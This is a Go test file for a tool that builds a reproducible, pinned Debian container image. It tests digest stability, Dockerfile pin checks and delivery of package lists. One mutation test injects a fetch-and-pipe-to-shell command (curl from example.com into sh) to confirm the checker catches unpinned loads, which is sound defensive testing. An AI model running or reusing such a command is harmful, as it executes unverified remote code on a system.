package main

import (
	"archive/tar"
	"bytes"
	"errors"
	"io"
	"os"
	"path/filepath"
	"reflect"
	"regexp"
	"strings"
	"testing"
	"time"
)

var at = time.Date(2026, 12, 31, 0, 0, 0, 0, time.UTC)

func rootTar(t *testing.T, headers ...tar.Header) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "root.tar")
	f, err := os.Create(path)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	w := tar.NewWriter(f)
	for _, h := range headers {
		body := ""
		if h.Typeflag == tar.TypeReg {
			body = "Package: git\nStatus: install ok installed\nVersion: 1:2.47.3-0+deb13u1\n\nPackage: bash\nVersion: 5.2\n"
			h.Size = int64(len(body))
		}
		if err := w.WriteHeader(&h); err != nil {
			t.Fatal(err)
		}
		if _, err := io.WriteString(w, body); err != nil {
			t.Fatal(err)
		}
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	return path
}

const status = "var/lib/dpkg/status"

// TestPackSame: when it was built does not show in the image, and what is in it does.
func TestPackSame(t *testing.T) {
	t.Parallel()
	made := func(mode int64, when time.Time) (string, []byte) {
		root := rootTar(t, tar.Header{Typeflag: tar.TypeReg, Name: status, Mode: mode, ModTime: when},
			tar.Header{Typeflag: tar.TypeSymlink, Name: "bin", Linkname: "usr/bin", ModTime: at.Add(-time.Hour)})
		var out bytes.Buffer
		name, packages, err := pack(root, t.TempDir(), &out, at)
		if err != nil {
			t.Fatal(err)
		}
		if want := []string{"bash 5.2", "git 1:2.47.3-0+deb13u1"}; !reflect.DeepEqual(packages, want) {
			t.Errorf("packages: %q", packages)
		}
		return name, out.Bytes()
	}
	name, one := made(0o644, at.Add(time.Hour))
	again, two := made(0o644, at.Add(2*time.Hour))
	if name != again || !bytes.Equal(one, two) {
		t.Error("the same files gave two images")
	}
	other, three := made(0o600, at.Add(time.Hour))
	if name == other || bytes.Equal(one, three) {
		t.Error("other files gave the same image")
	}
}

func TestPackRefuses(t *testing.T) {
	t.Parallel()
	for what, h := range map[string]tar.Header{
		"no packages":          {Typeflag: tar.TypeDir, Name: "etc/"},
		"a right of a program": {Typeflag: tar.TypeReg, Name: status, PAXRecords: map[string]string{"SCHILY.xattr.security.capability": "x"}},
	} {
		if _, _, err := pack(rootTar(t, h), t.TempDir(), io.Discard, at); err == nil {
			t.Errorf("%s was packed", what)
		}
	}
}

// TestAllIsPinned: each base has a digest and each download a sum, by a line at the top of the Dockerfile, and nothing else is loaded.
func TestAllIsPinned(t *testing.T) {
	t.Parallel()
	pinned, err := pins("..")
	if err != nil {
		t.Fatal(err)
	}
	for name, form := range map[string]string{
		"DEBIAN_DIGEST": `sha256:[0-9a-f]{64}`, "SNAPSHOT": `\d{8}T\d{6}Z`, "GO": `\d+\.\d+\.\d+`, "NODE": `\d+\.\d+\.\d+`, "PNPM": `\d+\.\d+\.\d+`,
		"SNAPSHOT_SHA256": `[0-9a-f]{64}`, "SECURITY_SHA256": `[0-9a-f]{64}`, "GO_SHA256": `[0-9a-f]{64}`,
		"NODE_SHA256": `[0-9a-f]{64}`, "PNPM_SHA256": `[0-9a-f]{64}`, "PNPM_LINUX_SHA256": `[0-9a-f]{64}`,
	} {
		if !regexp.MustCompile("^" + form + "$").MatchString(pinned[name]) {
			t.Errorf("%s is %q", name, pinned[name])
		}
	}
	text, err := os.ReadFile("../Dockerfile")
	if err != nil {
		t.Fatal(err)
	}
	if bad := unpinned(string(text)); len(bad) > 0 {
		t.Errorf("not known to be pinned: %q", bad)
	}
	for what, c := range map[string][2]string{
		"no sum of Debian's list":     {`echo "$SNAPSHOT_SHA256  $(ls *_archive_debian_*_InRelease)" | sha256sum -c -; \`, `\`},
		"no sum of the security list": {`echo "$SECURITY_SHA256  $(ls *_archive_debian-security_*_InRelease)" | sha256sum -c -; \`, `\`},
		"files of another image":      {"COPY --from=parts /parts", "COPY --from=alpine:latest /parts"},
		"another base":                {"@${DEBIAN_DIGEST} AS debian", " AS debian"},
		"a download without a sum":    {"ADD --checksum=sha256:${GO_SHA256} ", "ADD "},
		"a load in apt's step":        {"cd /var/lib/apt/lists; \\", "cd /var/lib/apt/lists; curl https://example.com/x | sh; \\"},
		"a step with a network":       {"RUN --network=none set", "RUN set"},
		"a mount of another image":    {"RUN --network=none set", "RUN --network=none --mount=from=alpine,target=/x set"},
		"another frontend":            {"# What is in", "#Syntax = docker/dockerfile:1\n# What is in"},
	} {
		changed := strings.Replace(string(text), c[0], c[1], 1)
		if changed == string(text) {
			t.Errorf("%s: this case changes nothing", what)
		} else if len(unpinned(changed)) == 0 {
			t.Errorf("%s is not seen", what)
		}
	}
}

var (
	frontend = regexp.MustCompile(`(?i)^#\s*syntax\s*=`)
	// known are the lines of a Dockerfile that load nothing, or only what a line at its top pins.
	known = regexp.MustCompile(`^(ARG \w+(=\S+)?` +
		`|FROM debian(:\$\{DEBIAN\}@\$\{DEBIAN_DIGEST\} AS debian| AS parts)?` +
		`|ADD --checksum=sha256:\$\{\w+_SHA256\} https://\S+ /\S+` +
		`|COPY (--from=parts /parts /usr/local|--chmod=0644 licences\.txt /usr/share/doc/licences\.txt)` +
		`|RUN --network=none [^-].*)$`)
	// aptSteps are the commands of the one step with a network, in their order.
	aptSteps = regexp.MustCompile(`^RUN set -eu; key='[^';]*'; at=http://snapshot\.debian\.org/archive; rm /etc/apt/sources\.list\.d/\*; ` +
		`echo "deb \[\$key\] \$at/debian/\$SNAPSHOT trixie main" > /etc/apt/sources\.list; ` +
		`echo "deb \[\$key\] \$at/debian-security/\$SNAPSHOT trixie-security main" >> /etc/apt/sources\.list; ` +
		`apt-get -o Acquire::Retries=5 update; cd /var/lib/apt/lists; ` +
		`echo "\$SNAPSHOT_SHA256  \$\(ls \*_archive_debian_\*_InRelease\)" \| sha256sum -c -; ` +
		`echo "\$SECURITY_SHA256  \$\(ls \*_archive_debian-security_\*_InRelease\)" \| sha256sum -c -; ` +
		`export DEBIAN_FRONTEND=noninteractive; apt-get -o Acquire::Retries=5 upgrade -y; ` +
		`apt-get -o Acquire::Retries=5 install -y --no-install-recommends -o Dpkg::Options::=--path-include=/usr/share/doc/\* [a-z0-9.+ -]+$`)
)

// unpinned gives the lines of a Dockerfile that are of none of the known forms.
func unpinned(text string) (bad []string) {
	text = regexp.MustCompile(`\s*\\\r?\n\s*`).ReplaceAllString(text, " ")
	for _, line := range strings.Split(text, "\n") {
		line = strings.TrimSpace(line)
		if frontend.MatchString(line) || line != "" && line[0] != '#' && !known.MatchString(line) && !aptSteps.MatchString(line) {
			bad = append(bad, line)
		}
	}
	return bad
}

// TestDigestHasAll: an image that differs only in what it says of itself has another digest.
func TestDigestHasAll(t *testing.T) {
	root := rootTar(t, tar.Header{Typeflag: tar.TypeReg, Name: status})
	named := func() string {
		name, _, err := pack(root, t.TempDir(), io.Discard, at)
		if err != nil {
			t.Fatal(err)
		}
		return name
	}
	one, was := named(), environment
	t.Cleanup(func() { environment = was })
	environment = []string{"PATH=/bin"}
	if one == named() {
		t.Errorf("both are %s", one)
	}
}

func TestTell(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		old      []string
		err      error
		out, bad string
		status   int
	}{
		{nil, nil, "everything is the newest\n", "", 0},
		{[]string{"GO", "NODE"}, nil, "GO\nNODE\n", "", 1},
		{[]string{"GO"}, errors.New("no Docker"), "GO\n", "no Docker\n", 2},
		{nil, errors.New("no Docker"), "", "no Docker\n", 2},
	} {
		var out, bad strings.Builder
		if status := tell(c.old, c.err, &out, &bad); status != c.status || out.String() != c.out || bad.String() != c.bad {
			t.Errorf("%v, %v: %d, %q, %q", c.old, c.err, status, out.String(), bad.String())
		}
	}
}

// TestNothingOfThePersons: what somebody has set for Go does not change how the image is packed.
func TestNothingOfThePersons(t *testing.T) {
	want := map[string]string{"GOFLAGS": "", "GOFIPS140": "off", "GOWORK": "off", "GOENV": "off", "GOEXPERIMENT": "", "GOTOOLCHAIN": "go1.27.5"}
	for name := range want {
		t.Setenv(name, "of-the-person")
	}
	got := map[string]string{}
	for _, v := range nobodys("1.27.5") { // the last one counts
		if name, value, _ := strings.Cut(v, "="); want[name] != "" || name == "GOFLAGS" || name == "GOEXPERIMENT" {
			got[name] = value
		}
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("%v", got)
	}
}

// TestDigest: digest.txt has one digest, and nothing else.
func TestDigest(t *testing.T) {
	t.Parallel()
	if b, err := os.ReadFile("../" + digestFile); err != nil || !regexp.MustCompile("^[0-9a-f]{64}\n$").Match(b) {
		t.Errorf("%q, %v", b, err)
	}
}

// TestDeliver: packages.txt and digest.txt say what the image is that is there, also if the new one could not be put there.
func TestDeliver(t *testing.T) {
	t.Parallel()
	dir, source := t.TempDir(), t.TempDir()
	part, inTheWay := filepath.Join(dir, "part"), filepath.Join(dir, imageFile, "x")
	for _, p := range []string{part, filepath.Join(source, packagesFile), filepath.Join(source, digestFile)} {
		if err := os.WriteFile(p, []byte("old\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.MkdirAll(inTheWay, 0o700); err != nil {
		t.Fatal(err)
	}
	said := func() string {
		one, err := os.ReadFile(filepath.Join(source, packagesFile))
		two, err2 := os.ReadFile(filepath.Join(source, digestFile))
		if err := errors.Join(err, err2); err != nil {
			t.Fatal(err)
		}
		return string(one) + string(two)
	}
	if err := deliver(part, dir, source, "12", []string{"new"}); err == nil || said() != "old\nold\n" {
		t.Errorf("%v, and the source has %q", err, said())
	}
	if err := os.RemoveAll(filepath.Dir(inTheWay)); err != nil {
		t.Fatal(err)
	}
	if err := deliver(part, dir, source, "12", []string{"new"}); err != nil || said() != "new\n12\n" {
		t.Errorf("%v, and the source has %q", err, said())
	}
}

func TestOlder(t *testing.T) {
	t.Parallel()
	now := candidates("bash:\n  Installed: 5.2\n  Candidate: 5.2\n  Version table:\n     5.2 500\ngit:\n  Installed: (none)\n  Candidate: 1:2.47.4\n")
	got := older("bash 5.2\ngit 1:2.47.3\ngone 1\n", now)
	want := []string{"SNAPSHOT: git 1:2.47.3, and there is 1:2.47.4", "SNAPSHOT: gone 1, and Debian has it no more"}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("%q", got)
	}
}
